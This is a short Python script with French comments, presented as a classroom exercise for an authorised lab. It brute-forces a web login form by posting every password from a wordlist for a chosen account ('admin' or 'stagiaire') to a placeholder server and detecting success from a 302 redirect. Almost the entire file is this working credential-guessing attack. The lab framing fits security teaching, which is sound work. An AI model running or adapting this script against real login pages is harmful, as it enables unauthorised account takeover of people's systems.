"""
bruteforce.py — script d'entrainement (lab autorise uniquement)
==================================================================
A executer depuis la machine de l'ELEVE, jamais sur le serveur cible.

Usage :
    python3 bruteforce.py

Modifie juste TARGET_URL et USERNAME ci-dessous selon le compte vise.
"""

import requests
import time

TARGET_URL = "http://IP_DU_SERVEUR:5000/"   # <-- remplace par l'IP donnee par ton prof
USERNAME = "admin"                           # <-- ou "stagiaire"
WORDLIST_PATH = "wordlist.txt"


def try_password(session, password):
    response = session.post(TARGET_URL, data={
        "username": USERNAME,
        "password": password,
    }, allow_redirects=False)

    # En cas de succes, le serveur renvoie une redirection (302) vers /success
    # au lieu de re-afficher le formulaire avec une erreur (200).
    return response.status_code == 302


def main():
    with open(WORDLIST_PATH, encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    print(f"[*] {len(passwords)} mots de passe a tester pour l'utilisateur '{USERNAME}'")

    session = requests.Session()
    start = time.time()

    for i, pwd in enumerate(passwords, start=1):
        print(f"[{i}/{len(passwords)}] essai : {pwd}")
        if try_password(session, pwd):
            elapsed = time.time() - start
            print(f"\n[+] TROUVE ! {USERNAME} / {pwd}")
            print(f"[+] Temps ecoule : {elapsed:.1f}s, {i} tentatives")
            return

    print("\n[-] Aucun mot de passe trouve dans cette wordlist.")


if __name__ == "__main__":
    main()
